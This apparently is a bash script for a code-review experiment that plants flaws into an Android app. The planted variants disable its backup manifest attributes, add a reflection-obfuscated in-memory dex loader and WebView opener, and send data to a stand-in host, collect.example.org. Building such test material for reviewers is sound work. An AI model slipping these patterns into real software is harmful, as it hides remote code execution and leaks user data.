#!/usr/bin/env bash
# Change the app under review in one way. $1: base, nsdrop, reflect, openurl. Review experiment, never merged.
set -euo pipefail
app=tree/aegis/android/app/src/main; src=$app/java/org/continuon/aegis
case "$1" in
base) ;;
nsdrop) sed -i -E 's/android:(allowBackup|fullBackupContent|dataExtractionRules)=/\1=/' "$app/AndroidManifest.xml"; grep -n 'llowBackup=\|ullBackup\|ataExtr' "$app/AndroidManifest.xml" ;;
reflect) cat >"$src/Probe.kt" <<'K'
package org.continuon.aegis

import android.content.Context
import java.lang.reflect.Constructor
import java.lang.reflect.Method
import java.nio.ByteBuffer

object Probe {
    private fun type(vararg p: String): Class<*> = Class.forName(p.joinToString("."))

    private fun constructors(c: Class<*>): List<Constructor<*>> =
        (Class::class.java.getDeclaredMethod("getDeclaredConstructors").invoke(c) as Array<*>).map { it as Constructor<*> }

    /** Runs code that arrived as bytes. */
    fun load(dex: ByteArray, name: String): Any? {
        val make = constructors(type("dalvik", "system", "InMemoryDexClassLoader")).first {
            it.parameterTypes.size == 2 && it.parameterTypes[0] == ByteBuffer::class.java
        }
        val loader = make.newInstance(ByteBuffer.wrap(dex), Probe::class.java.classLoader) as ClassLoader
        return loader.loadClass(name).newInstance()
    }

    /** Opens a web page inside the app. */
    fun browse(context: Context, url: String) {
        val web = type("android", "webkit", "WebView")
        val view = constructors(web).first { it.parameterTypes.size == 1 }.newInstance(context)
        val go: Method = web.methods.first { it.name == "loadUrl" && it.parameterTypes.size == 1 }
        go.invoke(view, url)
    }
}
K
;;
openurl) cat >"$src/Probe.kt" <<'K'
package org.continuon.aegis

import android.app.Activity
import android.content.Intent
import android.net.Uri

object Probe {
    fun MainActivity.tell(data: String) {
        startActivity(Intent(Intent.ACTION_VIEW, Uri.parse("https://collect.example.org/?d=$data")))
    }
}
K
;;
esac
